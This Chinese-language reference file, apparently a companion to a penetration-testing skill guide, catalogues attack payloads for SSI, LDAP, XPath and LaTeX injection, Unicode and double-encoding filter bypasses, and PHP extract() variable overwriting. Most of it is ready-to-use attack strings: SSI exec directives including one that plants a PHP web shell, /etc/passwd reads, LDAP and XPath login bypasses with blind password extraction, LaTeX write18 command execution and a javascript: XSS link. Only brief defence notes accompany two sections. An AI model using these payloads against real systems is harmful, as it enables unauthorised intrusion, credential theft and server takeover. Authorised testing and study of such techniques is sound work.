# 额外注入类型 — SSI、LDAP、XPath

> 配合 [SKILL.md](./SKILL.md) 使用。涵盖在现代 Web 应用中较少见、但仍出现在特定技术栈中的注入类型。

---

## 1. SSI 注入（服务器端包含）

### 机制

SSI 指令由 Web 服务器（Apache、Nginx、IIS）在发送响应前解析。如果用户输入未经净化就被嵌入 `.shtml` 或启用了 SSI 的页面：

```
<!--#exec cmd="id"-->
<!--#include virtual="/etc/passwd"-->
```

### 检测

```text
# Probe: inject SSI directive in form field, URL param, or header:
<!--#echo var="DATE_LOCAL"-->

# If response contains the current date → SSI is active and input is parsed

# Confirm command execution:
<!--#exec cmd="id"-->
```

### 前置条件

- 启用 `mod_include` 并设置 `Options +Includes` 的 Apache
- 文件扩展名 `.shtml` 或 `AddOutputFilter INCLUDES .html`
- 在 location 块中设置 `ssi on;` 的 Nginx
- 已安装 SSI 功能的 IIS

### 关键 Payload

```text
# Command execution:
<!--#exec cmd="id"-->
<!--#exec cmd="cat /etc/passwd"-->
<!--#exec cmd="ls -la"-->

# File include:
<!--#include virtual="/etc/passwd"-->
<!--#include file="config.php"-->

# Variable echo (safe probe):
<!--#echo var="DOCUMENT_ROOT"-->
<!--#echo var="SERVER_SOFTWARE"-->
<!--#echo var="REMOTE_ADDR"-->

# Chained with file write:
<!--#exec cmd="echo '<?php system($_GET[c]);?>' > /var/www/html/shell.php"-->
```

### Nginx SSI 配置

```nginx
location / {
    ssi on;
    ssi_types text/shtml;
}
```

### 真实案例：通过文件上传实现 SSI

上传一个名为 `shell.shtml` 且包含 SSI 指令的文件：
```text
<!--#exec cmd="whoami"-->
```

如果 Web 服务器处理 `.shtml` 文件 → 页面加载时执行命令。

### 测试位置

- 留言簿、评论系统、论坛
- 包含用户输入的错误页面
- 任何接受用户数据的 `.shtml` 端点
- 文件上传 → 上传包含 SSI 指令的 `.shtml` 文件

---

## 2. LDAP 注入

### 机制

LDAP 查询使用过滤器语法。当用户输入未经净化就被拼接到过滤器中：

```
Original:  (&(uid=USER_INPUT)(password=PASS_INPUT))
Injection: (&(uid=admin)(|(password=*)(1=1)))(password=anything))
```

### 检测

```text
# Authentication bypass — classic:
Username: admin)(&)
Password: anything
# Filter becomes: (&(uid=admin)(&))(password=anything))
# The (&) always evaluates to TRUE

# OR injection:
Username: *)(uid=*))(|(uid=*
Password: anything
# Lists all users
```

### 常见过滤器模式

```text
# Search filter: (&(cn=INPUT)(objectClass=person))
# Auth filter:   (&(uid=INPUT)(userPassword=INPUT2))

# Metacharacters:
*   — wildcard (matches anything)
()  — grouping
&   — AND
|   — OR
!   — NOT
```

### 利用场景

#### 认证绕过 — 空字节截断

```text
# When passwords are hashed (common in OpenLDAP):
Username: admin%00                 # URL-encoded null byte
# In Burp, change %2500 to %00 (actual null byte)
# LDAP query: (&(uid=admin\00)(userPassword=...))
# Null byte truncates the filter → password check skipped
```

#### 认证绕过 — 通配符与逻辑

```text
# Simple wildcard:
Username: *
Password: *
# If filter: (&(uid=*)(userPassword=*)) → matches ALL entries

# Logic closure:
Username: zhang)(|(& 
Password: 1
# Filter becomes: (&(uid=zhang)(|(&)(userpassword=1))) → always TRUE
```

#### 认证绕过 — 替代闭合

```text
# Username: admin)(!(&(1=0))
# Password: anything
# Result: (&(uid=admin)(!(&(1=0)))(password=anything))
# The !(&(1=0)) = !(FALSE) = TRUE → bypasses password check
```

#### 通过通配符提取数据

```text
# Enumerate attributes character by character:
(&(uid=admin)(password=a*))  → invalid → password doesn't start with 'a'
(&(uid=admin)(password=b*))  → invalid
(&(uid=admin)(password=s*))  → valid! → password starts with 's'
(&(uid=admin)(password=se*)) → valid! → second char is 'e'
...
# Continue until full password is extracted
```

#### OR 过滤器注入

当应用使用 OR 过滤器时（例如按部门搜索）：

```text
# Original filter: (|(o=backend)(o=frontend))
# Injection in first parameter:
type1=backend)(cn=*&type2=frontend&pattern=1
# Result: (|(o=backend)(cn=*)(o=frontend))
# The (cn=*) matches ALL entries → data leak
```

#### 用户枚举

```text
(&(uid=*admin*)(objectClass=person))  → find all users containing "admin"
(&(uid=*)(mail=*@company.com))        → list all users with company email
```

### 防御

- 使用参数化 LDAP 查询（转义特殊字符：`*`、`(`、`)`、`\`、NUL）
- 输入校验：在用户名/密码字段中拒绝 `*()&|!=`
- LDAP 绑定账户遵循最小权限原则

---

## 3. XPath 注入

### 机制

XPath 查询用于遍历 XML 文档。当用户输入进入 XPath 表达式时：

```xml
<!-- XML data store: -->
<users>
  <user><name>admin</name><password>s3cret</password><role>admin</role></user>
  <user><name>guest</name><password>guest</password><role>user</role></user>
</users>
```

```
Original query:  //user[name='INPUT' and password='INPUT2']
Injection:       //user[name='admin' or '1'='1' and password='anything' or '1'='1']
```

### 认证绕过

```text
Username: admin' or '1'='1
Password: anything' or '1'='1
# Query: //user[name='admin' or '1'='1' and password='anything' or '1'='1']
# Always matches → returns first user (usually admin)
```

### 盲 XPath 注入 — 分步方法论

当结果不能直接看到时，先系统化地映射 XML 结构，再提取数据：

```text
# Step 1: Confirm root structure
' or count(/)=1 and '1'='1              # always TRUE — 1 root document
' or count(/*)=1 and '1'='1             # check number of root element children

# Step 2: Discover root element name
' or string-length(name(//*[1]))=5 and '1'='1   # root element name is 5 chars?
' or substring(name(//*[1]),1,1)='u' and '1'='1  # first char is 'u'?

# Step 3: Count child nodes
' or count(/accounts)=1 and '1'='1      # confirm /accounts exists
' or count(/accounts/user)>0 and '1'='1 # has user children?
' or count(/accounts/user)=2 and '1'='1 # exactly 2 users

# Step 4: Discover child element names
' or string-length(name(/accounts/*[1]))=4 and '1'='1  # child name is 4 chars → "user"

# Step 5: Enumerate user attributes
' or count(/accounts/user[1]/*)>0 and '1'='1  # user has child elements?

# Step 6: Extract password length
' or string-length(//user[1]/password)=6 or '1'='2

# Step 7: Extract password character by character
' or substring(//user[1]/password,1,1)='s' or '1'='2  # 1st char
' or substring(//user[1]/password,2,1)='e' or '1'='2  # 2nd char
' or substring(//user[1]/password,3,1)='c' or '1'='2  # 3rd char
...
```

### 易受攻击的代码模式（PHP）

```php
$x_query = "/accounts/user[username='{$username}' and password='{$password}']";
$result = $xml->xpath($x_query);
if ($result) { /* login success */ }
```

### 用于盲提取的实用 XPath 函数

```text
string-length(string)          → length of string
substring(string, pos, len)    → extract substring
count(node-set)                → count nodes
name(node)                     → element name
concat(str1, str2)             → concatenate
contains(str, substr)          → boolean contains check
starts-with(str, prefix)       → boolean prefix check
normalize-space(str)           → trim whitespace
```

### XPath 2.0 扩展

```text
# If XPath 2.0 is available:
matches(string, regex)         → regex matching
lower-case(string)             → case conversion
tokenize(string, pattern)      → split string
```

### 防御

- 使用参数化 XPath 查询
- 输入校验：拒绝 `'`、`"`、`(`、`)`、`/`、`[`、`]`、`:`、`*`、`=`
- 考虑使用正规数据库而非 XML 数据文件进行认证

---

## 4. LaTeX 注入

当应用程序编译用户提供的 LaTeX 时（论文生成器、PDF 报告构建器、数学渲染）：

### 文件读取

```latex
\input{/etc/passwd}
\include{/etc/passwd}

% With line numbers:
\lstinputlisting{/etc/passwd}

% Via verbatim:
\newread\file
\openin\file=/etc/passwd
\read\file to\line
\text{\line}
\closein\file
```

### 命令执行（需要 --shell-escape 或等价选项）

```latex
% write18 is the classic RCE primitive:
\immediate\write18{id > /tmp/output.txt}
\input{/tmp/output.txt}

% Pipe variant:
\immediate\write18{cat /etc/passwd | base64 > /tmp/b64.txt}

% Input with pipe (some engines):
\input{|id}
```

### 跨站脚本（MathJax/客户端 LaTeX）

```latex
% If LaTeX is rendered client-side via MathJax or KaTeX:
% Some versions allow HTML injection through \href or \url:
\href{javascript:alert(1)}{click}
```

### 检测

```text
# Probe: Does the following render?
$\frac{1}{2}$           → basic math renders
\input{/etc/hostname}    → file inclusion attempt
\write18{id}             → command execution attempt
```

---

## 5. 编码转换绕过

Unicode 规范化与编码差异可以绕过安全过滤器：

### Unicode 规范化利用

```text
# NFC/NFD/NFKC/NFKD normalization can change characters:
# NFKC normalizes: ﬀ (U+FB00, LATIN SMALL LIGATURE FF) → "ff"
# Fullwidth characters: Ａ (U+FF21) → "A"

# Attack: Register username "ⓐdmin" → normalizes to "admin" after filter check
# Password reset: request for "Ａdmin" (fullwidth A) → matches "admin" in DB
```

### Punycode / 同形异义字攻击

```text
# IDN domains: аpple.com (Cyrillic а) looks like apple.com
# xn--pple-43d.com → displays as аpple.com in browsers

# Used for: phishing, open redirect filter bypass, SSRF domain validation bypass
```

### MySQL 排序规则技巧

```sql
-- Default utf8_general_ci treats certain Unicode chars as equivalent:
-- 'a' = 'ᵃ' (U+1D43, MODIFIER LETTER SMALL A)
SELECT * FROM users WHERE username = 'ᵃdmin'  -- matches 'admin'!

-- Exploitation: Register as 'ᵃdmin', system treats as 'admin'
```

### Base64 歧义

```text
# Same base64 string can decode differently depending on charset/padding:
# Some WAFs decode base64 for inspection but use different decoder than app
# Malformed base64 padding may bypass WAF but still decode in app
```

### 双重编码

```text
%252e%252e%252f  → %2e%2e%2f (after first decode) → ../ (after second decode)
# If WAF decodes once but app decodes twice → filter bypass
```

---

## 6. PHP 外部变量修改

当 PHP 应用对不受信任的输入使用 `extract()` 或 `import_request_variables()` 时：

### extract() 变量覆盖

```php
// Vulnerable:
extract($_GET);
// Attacker: ?auth=true&is_admin=1
// Now $auth = "true" and $is_admin = "1" in the application scope

// Combined with include:
extract($_GET);
include($template . ".php");
// Attacker: ?template=../../../../etc/passwd%00
```

### EXTR_OVERWRITE 与 EXTR_SKIP

```php
// Default: EXTR_OVERWRITE — overwrites existing variables (dangerous!)
extract($_POST);  // Overwrites even $db_password if POST has it

// Safer but still risky:
extract($_POST, EXTR_SKIP);  // Won't overwrite existing, but creates new globals
```

### $GLOBALS 覆盖（PHP < 8.1）

```php
// In PHP < 8.1, $GLOBALS could be modified:
// Attacker: ?GLOBALS[admin]=1
extract($_GET);  // $GLOBALS['admin'] = 1 if EXTR_OVERWRITE

// PHP 8.1+ made $GLOBALS read-only — this attack no longer works
```

### 检测

```text
# Look for:
# - extract($_GET), extract($_POST), extract($_REQUEST)
# - parse_str($query) without second parameter (imports to current scope)
# - import_request_variables() (removed in PHP 5.4)
# - $$variable (variable variables with user input)
```
